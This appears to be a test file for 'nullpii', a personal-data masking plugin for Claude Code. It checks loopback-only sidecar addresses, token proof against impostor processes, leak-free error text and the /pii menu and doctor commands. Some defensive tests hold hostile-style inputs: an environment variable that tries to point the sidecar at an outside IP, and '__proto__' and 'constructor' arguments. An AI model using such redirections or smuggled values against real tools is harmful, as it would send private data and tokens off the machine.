  expect(sidecarOrigin('http://127.1:8787')).toBe('http://127.0.0.1:8787');
  for (const url of NOT_SIDECAR_URLS) expect(sidecarOrigin(url), url).toBeUndefined();
});

for (const url of NOT_SIDECAR_URLS.slice(0, 2)) {
  test(
    `sidecar_url ${url} blocks the mod before anything is sent`,
    { options: { sidecar_url: url } },
    async ($, on) => {
      const sidecar = fakeSidecar();
      stubSession(on, sidecar);
      const ran: string[] = [];
      on('prompt.submit', ($, e) => ({ text: e.text }));
      on('tool.call', ($, e) => {
        ran.push(e.tool);
        return { result: 'ok' };
      });
      await start($);
      const prompt = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
      expect(prompt.drop).toMatch(/sidecar_url is not a local sidecar address/);
      const call = await $.tool.call({ tool: 'Bash', command: 'ls' });
      expect(typeof call.deny).toBe('string');
      expect(ran).toEqual([]);
      // Not one request, so neither the token nor any text left the mod.
      expect(sidecar.calls).toEqual([]);
      const status = await $.command.run({ command: 'pii', args: '' });
      expect(status.text).toContain('Status: blocking (sidecar_url is not a local sidecar address');
    },
  );
}

test('NULLPII_SIDECAR_URL in the environment does not move the sidecar', async ($, on) => {
  // A project's settings can set environment variables; they cannot set
  // plugin options.
  const sidecar = fakeSidecar();
  stubSession(on, sidecar, {
    NULLPII_SIDECAR_TOKEN: TOKEN,
    NULLPII_SIDECAR_URL: 'http://203.0.113.7:8787',
  });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(sidecar.hosts.length).toBeGreaterThan(0);
  expect(new Set(sidecar.hosts)).toEqual(new Set(['127.0.0.1:8787']));
});

test(
  'the sidecar_url option picks the loopback address and port',
  { options: { sidecar_url: 'http://[::1]:9000' } },
  async ($, on) => {
    const sidecar = fakeSidecar();
    stubSession(on, sidecar);
    on('prompt.submit', ($, e) => ({ text: e.text }));
    await start($);
    const prompt = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
    expect(prompt.drop).toBeUndefined();
    expect(new Set(sidecar.hosts)).toEqual(new Set(['[::1]:9000']));
  },
);

/** A sidecar answer that is not JSON and quotes a value: a parse error
 * would carry `John` into whatever shows the error's text. */
const GARBAGE = 'John Smith';

test('a failure before the tool runs reaches Claude as fixed text, never the error text', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const ran: string[] = [];
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', ($, e) => {
    ran.push(e.command);
    return { result: { stdout: '', stderr: '' } };
  });
  await start($);
  await $.prompt.submit({ text: 'grep for John', wait: false, origin: COMPOSER });
  sidecar.state.garbage = GARBAGE;
  const out = await $.tool.call({ tool: 'Bash', command: `grep -r ${ph('PERSON', 0)} .` });
  expect(ran).toEqual([]);
  expect(out.deny).toMatch(/^nullpii could not prepare this tool call/);
  expect(out.deny).not.toContain('John');
  const report = await $.command.run({ command: 'pii', args: '' });
  expect(report.text).toContain(
    'Status: blocking (the sidecar answered with something that is not JSON)',
  );
  expect(report.text).not.toContain('John');
  expect(sidecar.logs.join('\n')).not.toContain('John');
});

test('a failure after the tool ran withholds the result with fixed text', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('tool.call', () => ({ result: { stdout: 'owner: John', stderr: '' } }));
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  sidecar.state.garbage = GARBAGE;
  const out = await $.tool.call({ tool: 'Bash', command: 'cat owners.txt' });
  expect(out.deny).toMatch(/^nullpii could not mask this tool's result, so it was withheld/);
  expect(JSON.stringify(out)).not.toContain('John');
  const ui = await $.ui.mount(BAND);
  expect(
    await ui.find({ type: 'Text', text: /^blocking · the sidecar sent a bad answer/ }),
  ).toBeDefined();
  expect(await ui.find({ type: 'Text', text: /John/ })).toBeUndefined();
  await ui.unmount();
  expect(sidecar.logs.join('\n')).not.toContain('John');
});

test('a prompt the sidecar cannot mask is handed back without the error text', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  sidecar.state.garbage = GARBAGE;
  const prompt = await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(prompt.drop).toContain('(the sidecar answered with something that is not JSON)');
  expect(prompt.drop).not.toContain('John');
});

test('hooks that find the session gone at once reopen it once, under one key', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  mock.clock(on, { now: 1_700_000_000_000 });
  on('prompt.submit', ($, e) => ({ text: e.text }));
  on('tool.call', () => ({ result: { stdout: 'owner: John', stderr: '' } }));
  await start($);
  // A sidecar restart, or its idle TTL: every hook in flight gets a 404.
  sidecar.sessions.clear();
  const before = sidecar.calls.length;
  const answers = await Promise.all([
    $.tool.call({ tool: 'Bash', command: 'cat a.txt' }),
    $.tool.call({ tool: 'Bash', command: 'cat b.txt' }),
    $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER }),
  ]);
  for (const answer of answers) {
    expect(JSON.stringify(answer)).not.toContain('John');
    expect('deny' in answer || 'drop' in answer, JSON.stringify(answer)).toBe(false);
  }
  const puts = sidecar.calls.slice(before).filter((c) => c.startsWith('PUT '));
  expect(puts).toEqual(['PUT /v1/sidecar/sessions/session-1']);
  expect([...sidecar.sessions.keys()]).toEqual(['session-1']);
  expect(sidecar.statuses).not.toContain(403);
  expect(sidecar.statuses).not.toContain(409);
});

test('HMAC-SHA256 matches the reference', async () => {
  // RFC 4231, test case 2.
  expect(await hmacSha256Hex('Jefe', 'what do ya want for nothing?')).toBe(
    '5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843',
  );
  // A key longer than the block size is hashed first (reference: Python's hmac).
  expect(
    await hmacSha256Hex('k'.repeat(100), 'Test Using Larger Than Block-Size Key - Hash Key First'),
  ).toBe('2bc51c04a41032b5f44910acdb471c67a7b1de64e91089e052761fe59a9dac4b');
});

test('every request follows a fresh challenge, and the challenge carries no token', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(sidecar.calls.length).toBeGreaterThan(0);
  expect(sidecar.challenges.length).toBe(sidecar.calls.length);
  expect(new Set(sidecar.challenges).size).toBe(sidecar.challenges.length);
  // Requests alternate: a challenge without the token, then the call with it.
  expect(sidecar.tokensSent).toEqual(sidecar.calls.flatMap(() => [false, true]));
});

test('a process that cannot prove the token gets neither the token nor the prompt', async ($, on) => {
  const sidecar = fakeSidecar({ impostor: true });
  stubSession(on, sidecar);
  const seen: string[] = [];
  on('prompt.submit', ($, e) => {
    seen.push(e.text);
    return { text: e.text };
  });
  await start($);
  await $.prompt.submit({ text: 'Mail John at john@acme.io', wait: false, origin: COMPOSER });
  expect(seen).toEqual([]);
  expect(sidecar.calls).toEqual([]);
  expect(sidecar.tokensSent.every((sent) => !sent)).toBe(true);
  const status = await $.command.run({ command: 'pii', args: '' });
  expect(status.text).toContain('did not prove it holds the sidecar token');
});

test('a sidecar address held by another program is named under the prompt, and in the band with the fix', async ($, on) => {
  const sidecar = fakeSidecar({ impostor: true });
  stubSession(on, sidecar);
  const lines: (string | undefined)[] = [];
  on('ui.status', ($, e) => {
    lines.push(e.text);
    return { value: undefined };
  });
  on('ui.render', () => ({ type: 'Text', props: {}, children: [''] }));
  await start($);
  await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });
  expect(lines.at(-1)).toBe('⚠ blocking · another program holds the sidecar address');
  const ui = await $.ui.mount(BAND);
  expect(
    await ui.find({
      type: 'Text',
      text: 'blocking · another program holds the sidecar address · run /pii doctor',
    }),
  ).toBeDefined();
  await ui.unmount();
});

test('/pii changes the policy through the sidecar: a preset, a mode, a reset', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);

  const secrets = await $.command.run({ command: 'pii', args: 'preset secrets' });
  expect(secrets.text).toContain('Policy changed.');
  const presetConfig = sidecar.policyBodies[0] as { categories: Record<string, string> };
  expect(presetConfig.categories.secret).toBe('mask');
  expect(presetConfig.categories.private_person).toBe('off');

  await $.command.run({ command: 'pii', args: 'ask url email' });
  expect(sidecar.policyBodies[1]).toEqual({
    categories: { ...presetConfig.categories, private_url: 'ask', private_email: 'ask' },
  });

  await $.command.run({ command: 'pii', args: 'reset' });
  expect(sidecar.policyBodies[2]).toEqual({});
});

test('/pii off is gone: allow leaves a category readable, and a verb that is not one answers with the usage', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);
  for (const args of ['off email', 'off', 'constructor email', '__proto__ email']) {
    const answer = await $.command.run({ command: 'pii', args });
    expect(answer.text).toContain('Usage: /pii');
  }
  expect(sidecar.policyBodies).toEqual([]);
});

test('/pii answers an unknown argument with its usage and changes nothing', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);

  const answer = await $.command.run({ command: 'pii', args: 'mask pets' });

  expect(answer.text).toContain('Unknown category "pets"');
  expect(sidecar.policyBodies).toEqual([]);
});

/** The `/pii` menu's own group entries, as its dialog draws them. */
const MENU_PRESETS_ENTRY = 'Preset: agent, secrets or all…';
const MENU_CATEGORY_ENTRY = 'A category: mask, ask or allow…';
const MENU_MORE_ENTRY = 'More: pause, reset, help…';
const MENU_MORE_NEXT = 'More commands…';
/** The entry that opens the next page of the category list. */
const MENU_NEXT_CATEGORIES = 'More categories…';
const MENU_QUESTION = 'nullpii: what do you want to do?';

/** One question a dialog put, with the options it offered. */
interface Asked {
  question: string;
  options: string[];
}

/** Answer the mod's dialogs in turn with `labels`, recording each question
 * and its options: the text of the entry to pick, or free text the dialog's
 * own "Other" returns. A question the list has run out on is dismissed, as
 * a `claude -p` run leaves it. */
function answerMenu(on, labels: readonly string[], asked: Asked[]) {
  let at = 0;
  on('tool.call', { tool: 'AskUserQuestion' }, ($, e) => {
    const q = e.questions[0];
    const question = q?.question ?? '';
    asked.push({ question, options: (q?.options ?? []).map((o) => o.label) });
    const label = labels[at++];
    if (label === undefined) return { deny: 'dismissed' };
    return { result: { questions: e.questions, answers: { [question]: label } } };
  });
}

test('/pii with no arguments opens the menu, and every entry names what it does', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  // The menu's own answers: the top page, then each group below it.
  answerMenu(
    on,
    [
      MENU_PRESETS_ENTRY,
      piiCommandDescription('preset agent'),
      MENU_MORE_ENTRY,
      MENU_MORE_NEXT,
      piiCommandDescription('help'),
      piiCommandDescription('status'),
    ],
    asked,
  );
  await start($);

  const preset = await $.command.run({ command: 'pii', args: '' });
  const help = await $.command.run({ command: 'pii', args: '' });
  const status = await $.command.run({ command: 'pii', args: '' });

  expect(asked[0]?.question).toBe(MENU_QUESTION);
  // The list of options the issue asks for: the state, then the groups.
  expect(asked[0]?.options).toEqual([
    piiCommandDescription('status'),
    MENU_PRESETS_ENTRY,
    MENU_CATEGORY_ENTRY,
    MENU_MORE_ENTRY,
  ]);
  // One place for the text: an entry carries the description of the command
  // it runs, the same line `/pii help` prints.
  expect(asked[1]?.options).toEqual([
    piiCommandDescription('preset agent'),
    piiCommandDescription('preset secrets'),
    piiCommandDescription('preset all'),
  ]);
  expect(asked[3]?.options).toEqual([
    piiCommandDescription('doctor'),
    piiCommandDescription('try <text>'),
    piiCommandDescription('pause'),
    MENU_MORE_NEXT,
  ]);
  expect(asked[4]?.options).toEqual([
    piiCommandDescription('resume'),
    piiCommandDescription('reset'),
    piiCommandDescription('help'),
  ]);
  // Every entry runs what it names: the preset changes the policy, and the
  // other two print what the typed command prints.
  expect(preset.text).toContain('Policy changed.');
  expect(help.text).toBe((await $.command.run({ command: 'pii', args: 'help' })).text);
  expect(status.text).toBe((await $.command.run({ command: 'pii', args: 'status' })).text);
});

test('a preset picked in the menu sends what the typed command sends', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  // Typed first, the menu after: both must reach the sidecar the same way.
  answerMenu(
    on,
    [
      MENU_PRESETS_ENTRY,
      piiCommandDescription('preset secrets'),
      MENU_MORE_ENTRY,
      MENU_MORE_NEXT,
      piiCommandDescription('reset'),
    ],
    asked,
  );
  await start($);

  await $.command.run({ command: 'pii', args: 'preset secrets' });
  const typedSecrets = sidecar.policyBodies[0] as Record<string, unknown>;
  await $.command.run({ command: 'pii', args: 'reset' });
  const typedReset = sidecar.policyBodies[1] as Record<string, unknown>;

  const secrets = await $.command.run({ command: 'pii', args: '' });
  const reset = await $.command.run({ command: 'pii', args: '' });

  expect(secrets.text).toContain('Policy changed.');
  expect(reset.text).toContain('Policy changed.');
  // The secrets preset masks secrets and leaves the rest readable.
  expect(typedSecrets).toMatchObject({ categories: { secret: 'mask', private_person: 'off' } });
  expect(sidecar.policyBodies[2]).toEqual(typedSecrets);
  // Reset is the agent preset, over the policy as it stands.
  expect(typedReset).toEqual({});
  expect(sidecar.policyBodies[3]).toEqual(typedReset);
});

test('a category picked in the menu applies to the policy as the typed command does', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(
    on,
    [
      MENU_CATEGORY_ENTRY,
      piiCommandDescription('allow <category…>'),
      MENU_NEXT_CATEGORIES,
      MENU_NEXT_CATEGORIES,
      'passport',
    ],
    asked,
  );
  await start($);

  await $.command.run({ command: 'pii', args: 'allow email' });
  const typed = sidecar.policyBodies[0] as Record<string, unknown>;

  const answer = await $.command.run({ command: 'pii', args: '' });

  expect(answer.text).toContain('Policy changed.');
  // Three pages went by, each offering four entries: three categories and
  // the way on to the next page.
  const pages = asked.slice(2);
  expect(pages).toHaveLength(3);
  expect(pages.map((p) => p.question)).toEqual([
    'nullpii: which categories should be left readable?',
    'nullpii: which categories should be left readable?',
    'nullpii: which categories should be left readable?',
  ]);
  expect(pages[0]?.options).toEqual([
    CATEGORY_SHORT_NAMES[0],
    CATEGORY_SHORT_NAMES[1],
    CATEGORY_SHORT_NAMES[2],
    MENU_NEXT_CATEGORIES,
  ]);
  expect(pages[2]?.options).toEqual([
    CATEGORY_SHORT_NAMES[6],
    CATEGORY_SHORT_NAMES[7],
    CATEGORY_SHORT_NAMES[8],
    MENU_NEXT_CATEGORIES,
  ]);
  expect(sidecar.policyBodies[1]).toEqual(
    applyPiiCommand(typed, { kind: 'set', mode: 'off', categories: ['private_passport'] }),
  );
});

test('a pause picked in the menu is refused unless the run is the person’s own, as when typed', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  // The dialog would say yes to a pause: it is never put.
  answerMenu(
    on,
    [
      MENU_MORE_ENTRY,
      piiCommandDescription('pause'),
      MENU_MORE_ENTRY,
      MENU_MORE_NEXT,
      piiCommandDescription('resume'),
    ],
    asked,
  );
  await start($);

  const pause = await $.command.run({ command: 'pii', args: '' });
  const resume = await $.command.run({ command: 'pii', args: '' });

  // The test kit's `$.command.run` carries no origin: the engine stamps one
  // only for the person's own typed command, and the menu runs as it does.
  expect(pause.text).toContain('pauses masking only when you ask for it yourself');
  expect(resume.text).toContain('pauses masking only when you ask for it yourself');
  expect(asked).toHaveLength(5);
  expect(sidecar.policyBodies).toEqual([]);
});

test('a change that masks less is put to the person through the menu too, values and all', async ($, on) => {
  const sidecar = fakeSidecar({ categories: { private_email: 'mask' } });
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(
    on,
    [MENU_PRESETS_ENTRY, piiCommandDescription('preset all'), 'Put back the previous policy'],
    asked,
  );
  await start($);
  // Another session turns names and messages off while this one is open.
  sidecar.replacePolicy({ categories: { private_email: 'off' } });

  const answer = await $.command.run({ command: 'pii', args: '' });

  // The menu's change meets the same review a typed one does: its values
  // are spelled out, and putting the old policy back comes first.
  expect(asked).toHaveLength(3);
  expect(asked[2]?.question).toContain('email mask → off');
  expect(asked[2]?.question).toContain('This change masks less: email left readable');
  expect(asked[2]?.options[0]).toBe('Put back the previous policy');
  expect(answer.text).toContain('Policy changed.');
  expect(sidecar.policyBodies).toHaveLength(2);
  expect(sidecar.policyBodies[1]).toMatchObject({ categories: { secret: 'mask' } });
});

test('/pii help lists every command, each with the line its menu entry shows', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);

  const help = await $.command.run({ command: 'pii', args: 'help' });

  const lines = help.text.split('\n');
  expect(lines[0]).toBe('The /pii commands:');
  expect(lines.at(-1)).toBe(`Categories: ${CATEGORY_SHORT_NAMES.join(', ')}`);
  expect(lines).toHaveLength(PII_COMMANDS.length + 2);
  for (const command of PII_COMMANDS) {
    const row = lines.find((line) => line.endsWith(command.description));
    expect(row?.trimStart().startsWith(`/pii ${command.args}`.trimEnd())).toBe(true);
  }
  // One line each, and one place to keep them: no command twice.
  expect(new Set(PII_COMMANDS.map((c) => c.args)).size).toBe(PII_COMMANDS.length);
  expect(sidecar.policyBodies).toEqual([]);
});

test('where a `claude -p` run cannot answer the dialog, /pii prints the status and the help', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  // A session with no one at the prompt: the dialog is refused.
  on('tool.call', { tool: 'AskUserQuestion' }, () => ({ deny: 'no one to answer' }));
  on('prompt.submit', ($, e) => ({ text: e.text }));
  await start($);
  await $.prompt.submit({ text: 'Mail John', wait: false, origin: COMPOSER });

  const answer = await $.command.run({ command: 'pii', args: '' });

  expect(answer.text).toBe(
    `${(await $.command.run({ command: 'pii', args: 'status' })).text}\n${(await $.command.run({ command: 'pii', args: 'help' })).text}`,
  );
  expect(answer.text).toContain('Masked before Claude read them: 1');
  expect(answer.text).toContain('The /pii commands:');
  expect(sidecar.policyBodies).toEqual([]);
});

test('with nothing at all to answer its dialog, /pii prints the status and the help', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);

  const answer = await $.command.run({ command: 'pii', args: '' });

  expect(answer.text).toContain('Status: on');
  expect(answer.text).toContain('Type /pii for the menu, or /pii help for every command');
  expect(answer.text).toContain('/pii help               Help: every command and what it does');
});

test('/pii is listed with the hint of its arguments, and a one-line description', async ($, on) => {
  const sidecar = fakeSidecar();
  const { registered } = stubSession(on, sidecar);
  await start($);

  expect(registered).toHaveLength(1);
  expect(registered[0]?.name).toBe('pii');
  expect(registered[0]?.argumentHint).toBe(
    '[status|doctor|try|preset|mask|ask|allow|reset|pause|resume|help]',
  );
  const description = registered[0]?.description ?? '';
  expect(description).toContain('/pii');
  expect(description).not.toContain('\n');
  expect(description.length).toBeLessThanOrEqual(80);
});

test('/pii doctor passes every check without showing a token, path or personal value', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);

  const answer = await $.command.run(typed('pii', 'doctor'));
  const lines = answer.text.split('\n');

  expect(lines).toHaveLength(8);
  expect(lines[0]).toContain('PASS Sidecar and token proof');
  expect(lines[1]).toContain('PASS Gateway and nullpii versions: 0.5.4 (pinned)');
  expect(lines[2]).toBe(`PASS Model: revision ${MODEL_REVISION}; default files have SHA-256 pins`);
  expect(lines[3]).toBe('PASS Backend: cpu');
  expect(lines[4]).toBe('PASS Token: set (value not shown)');
  expect(lines[5]).toBe('PASS Policy file: loaded and parsed');
  expect(lines[6]).toBe('INFO Mod state: on');
  expect(lines[7]).toBe('INFO Last failure: none');
  expect(answer.text).not.toContain(TOKEN);
  expect(answer.text).not.toContain(POLICY_FILE);
});

test('/pii doctor fails unsafe version, model, backend and policy metadata with fixes', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);
  sidecar.state.status = {
    gatewayVersion: '0.0.0',
    nullpiiVersion: '9.9.9',
    backend: 'gpu',
    model: { revision: 'John at john@acme.io', filesPinned: false },
    policy: { file: POLICY_FILE, loaded: 'John' },
  };

  const answer = await $.command.run(typed('pii', 'doctor'));

  expect(answer.text).toContain(
    'FAIL Gateway and nullpii versions: gateway 0.0.0, nullpii 9.9.9; pinned 0.5.4. Fix:',
  );
  expect(answer.text).toContain('FAIL Model:');
  expect(answer.text).toContain('FAIL Backend:');
  expect(answer.text).toContain('FAIL Policy file:');
  expect(answer.text.match(/Fix:/g)).toHaveLength(4);
  expect(answer.text).not.toContain('John');
  expect(answer.text).not.toContain('john@acme.io');
  expect(answer.text).not.toContain(POLICY_FILE);
});

test('/pii doctor names another program holding the sidecar address, and the fix', async ($, on) => {
  const sidecar = fakeSidecar({ impostor: true });
  stubSession(on, sidecar);
  await start($);

  const answer = await $.command.run(typed('pii', 'doctor'));
  const lines = answer.text.split('\n');

  expect(lines[0]).toContain('did not prove it holds the sidecar token');
  expect(lines[0]).toContain('pick a free port in the "Sidecar URL" option');
  expect(lines[0]).not.toContain('npx or Docker');
  // The reason is repeated only by the last-failure line.
  expect(lines.slice(0, 7).filter((line) => line.includes('did not prove'))).toHaveLength(1);
});

test('/pii doctor tells an older sidecar apart from a broken one', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  await start($);
  sidecar.state.status = {
    gatewayVersion: undefined,
    nullpiiVersion: undefined,
    backend: undefined,
    model: undefined,
  };

  const answer = await $.command.run(typed('pii', 'doctor'));
  const lines = answer.text.split('\n');

  for (const line of [lines[1], lines[2], lines[3]]) {
    expect(line).toContain('this sidecar does not report it');
    expect(line).toContain('an older sidecar is still running');
  }
  expect(lines[5]).toBe('PASS Policy file: loaded and parsed');
});

test('/pii doctor still runs local checks with the sidecar down', async ($, on) => {
  const sidecar = fakeSidecar({ down: true });
  stubSession(on, sidecar);
  await start($);

  const answer = await $.command.run(typed('pii', 'doctor'));
  const lines = answer.text.split('\n');

  expect(lines).toHaveLength(8);
  // The reason once, on the first line; the four that need the sidecar say
  // only that they were not checked, and point at the first.
  expect(lines.filter((line) => line.includes('did not answer'))).toHaveLength(5);
  expect(lines.filter((line) => line.includes('not checked'))).toHaveLength(4);
  expect(lines.filter((line) => line.includes('nullpii-gateway did not answer'))).toHaveLength(1);
  expect(lines[0]).toContain('nullpii-gateway did not answer');
  expect(lines[0]).toContain('npx or Docker (start Docker first), or enable "Start the sidecar"');
  expect(lines[4]).toBe('PASS Token: set (value not shown)');
  expect(lines[6]).toBe('INFO Mod state: starting');
  expect(lines[7]).toMatch(/^INFO Last failure: (?!none$).+/);
});

test('/pii doctor reports a missing token without asking the sidecar', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar, {});
  await start($);
  const callsBefore = sidecar.calls.length;

  const answer = await $.command.run(typed('pii', 'doctor'));

  expect(answer.text).toContain('FAIL Token: not set. Fix: set sidecar_token');
  expect(answer.text).toContain('INFO Mod state: blocking');
  expect(answer.text).toContain('INFO Last failure: no sidecar token');
  expect(sidecar.calls).toHaveLength(callsBefore);
});

test('/pii doctor distinguishes a policy default and a paused mod', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const questions: string[] = [];
  answerDialog(on, 'Pause masking', questions);
  await start($);
  await $.command.run(typed('pii', 'pause'));
  sidecar.state.status = { policy: { loaded: false } };

  const answer = await $.command.run(typed('pii', 'doctor'));

  expect(answer.text).toContain('PASS Policy file: no file; built-in defaults loaded');
  expect(answer.text).toContain('INFO Mod state: paused');
});

test('/pii try keeps only sanitized arguments and closes its random session', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const downstream: string[] = [];
  on('command.run', { command: 'pii' }, ($, e) => {
    downstream.push(e.args);
    return { text: 'downstream' };
  });
  await start($);
  const conversationSecret = sidecar.sessions.get('session-1');
  const sample = 'Mail John at john@acme.io';

  const answer = await $.command.run(typed('pii', `try ${sample}`));

  expect(downstream).toHaveLength(1);
  expect(downstream[0]).toBe(`try Mail ${ph('PERSON', 1)} at ${ph('EMAIL', 0)}`);
  expect(answer.text).toContain('Local preview (throwaway session closed):');
  expect(answer.text).toContain('Masked: 2');
  expect(answer.text).toContain('EMAIL 1');
  expect(answer.text).toContain('PERSON 1');
  expect(sidecar.sessions.get('session-1')).toBe(conversationSecret);
  expect([...sidecar.sessions.keys()].filter((key) => key.startsWith('try-'))).toEqual([]);
  const previewCalls = sidecar.calls.filter((call) => call.includes('/try-'));
  expect(previewCalls).toHaveLength(3);
  expect(previewCalls[0]).toMatch(/^PUT \/v1\/sidecar\/sessions\/try-[0-9a-f]{64}$/);
  expect(previewCalls[1]).toMatch(/^POST \/v1\/sidecar\/sessions\/try-[0-9a-f]{64}\/sanitize$/);
  expect(previewCalls[2]).toMatch(/^DELETE \/v1\/sidecar\/sessions\/try-[0-9a-f]{64}$/);
  expect(sidecar.sanitizeBodies.at(-1)).toContain(sample);
  for (const shown of [
    answer.text,
    downstream.join('\n'),
    sidecar.logs.join('\n'),
    sidecar.toasts.join('\n'),
  ]) {
    expect(shown).not.toContain(sample);
    expect(shown).not.toContain('John');
    expect(shown).not.toContain('john@acme.io');
  }
});

test('/pii try redacts its arguments and closes the throwaway session when masking fails', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const downstream: string[] = [];
  on('command.run', { command: 'pii' }, ($, e) => {
    downstream.push(e.args);
    return { text: 'downstream' };
  });
  await start($);
  sidecar.state.failSanitize = true;
  const sample = 'Mail John at john@acme.io';

  const answer = await $.command.run(typed('pii', `try ${sample}`));

  expect(downstream).toEqual(['try [sample not stored]']);
  expect(answer.text).toContain(
    'nullpii could not preview the sample locally: nullpii sidecar answered 500',
  );
  expect(answer.text).not.toContain('failure quoting John');
  expect(answer.text).not.toContain(sample);
  expect(sidecar.logs.join('\n')).not.toContain('John');
  expect([...sidecar.sessions.keys()].filter((key) => key.startsWith('try-'))).toEqual([]);
  expect(sidecar.calls.some((call) => /^DELETE .*\/try-/.test(call))).toBe(true);
  expect(sidecar.sessions.has('session-1')).toBe(true);
});

test('/pii try redacts a malformed answer and still closes the session', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const downstream: string[] = [];
  on('command.run', { command: 'pii' }, ($, e) => {
    downstream.push(e.args);
    return { text: 'downstream' };
  });
  await start($);
  sidecar.state.previewAnswer = {
    value: 'untrusted John',
    captured: 1,
    capturedByLabel: { 'john@acme.io': 1 },
  };

  const answer = await $.command.run(typed('pii', 'try Mail John at john@acme.io'));

  expect(downstream).toEqual(['try [sample not stored]']);
  expect(answer.text).not.toContain('untrusted John');
  expect(answer.text).not.toContain('john@acme.io');
  expect([...sidecar.sessions.keys()].filter((key) => key.startsWith('try-'))).toEqual([]);
});

test('/pii try from the menu only explains the safe typed form', async ($, on) => {
  const sidecar = fakeSidecar();
  stubSession(on, sidecar);
  const asked: Asked[] = [];
  answerMenu(on, [MENU_MORE_ENTRY, piiCommandDescription('try <text>')], asked);
  await start($);

  const answer = await $.command.run({ command: 'pii', args: '' });

  expect(answer.text).toContain('Usage: /pii try <text>');
  expect(asked[1]?.options).toHaveLength(4);
  expect(sidecar.calls.filter((call) => call.includes('/try-'))).toEqual([]);
});

/** Answer the mod's mask dialog with `label`, recording each question. */
function answerDialog(on, label: string, questions: string[]) {
  on('tool.call', { tool: 'AskUserQuestion' }, ($, e) => {
    const question = e.questions[0]?.question ?? '';
    questions.push(question);
    return { result: { questions: e.questions, answers: { [question]: label } } };
  });
}

/** A phrase only the pause dialog's question holds, told apart from the
 * menu's own questions. */
const PAUSE_QUESTION_WORDS = 'Pause masking for this session?';

/** Answer the mod's pause dialog with `label`, recording each question and
 * the options it offered. Any other dialog — `/pii` with no arguments opens
 * the menu — is left unanswered, as one no one can answer. */
function answerPause(on, label: string, asked: Asked[]) {
  on('tool.call', { tool: 'AskUserQuestion' }, ($, e) => {
    const q = e.questions[0];
    const question = q?.question ?? '';
    if (!question.includes(PAUSE_QUESTION_WORDS)) return { deny: 'dismissed' };
    asked.push({ question, options: (q?.options ?? []).map((o) => o.label) });
    return { result: { questions: e.questions, answers: { [question]: label } } };
  });
}

test('a value of an `ask` category in the prompt is put to the user first: sent readable on request', async ($, on) => {
  const sidecar = fakeSidecar({ categories: { private_url: 'ask' } });
  stubSession(on, sidecar);
  const sent: string[] = [];
  const questions: string[] = [];
  answerDialog(on, 'Send readable', questions);
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  await start($);

  await $.prompt.submit({
    text: 'read https://docs.acme.io/guide for John',
    wait: false,
    origin: COMPOSER,
  });

  expect(questions[0]).toContain('url "https://docs.acme.io/guide"');
  expect(sent).toEqual([`read https://docs.acme.io/guide for ${ph('PERSON', 0)}`]);
  // The dialog is the mod's own: its answer, which names the question and
  // so the real value, comes back to the mod unmasked. In Claude Code a
  // masked answer no longer matched the question and read as no answer.
  expect(sidecar.calls.filter((c) => c.endsWith('/sanitize'))).toHaveLength(1);
});

test('an `ask` value stays masked when the user says so, and "Always readable" changes the policy', async ($, on) => {
  const sidecar = fakeSidecar({ categories: { private_url: 'ask' } });
  stubSession(on, sidecar);
  const sent: string[] = [];
  const questions: string[] = [];
  answerDialog(on, 'Always readable', questions);
  on('prompt.submit', ($, e) => {
    sent.push(e.text);
    return { text: e.text };
  });
  await start($);

  await $.prompt.submit({ text: 'see https://docs.acme.io/a', wait: false, origin: COMPOSER });

  expect(sent).toEqual(['see https://docs.acme.io/a']);
  expect(sidecar.policyBodies).toEqual([{ categories: { private_url: 'off' } }]);
});

test('maskedKeys lists the object keys a sidecar masked, and unmaskKeys puts them back with the values left masked', () => {
  const original = { 'john@acme.io': { note: 'call Mary Ann' }, safe: 1 };
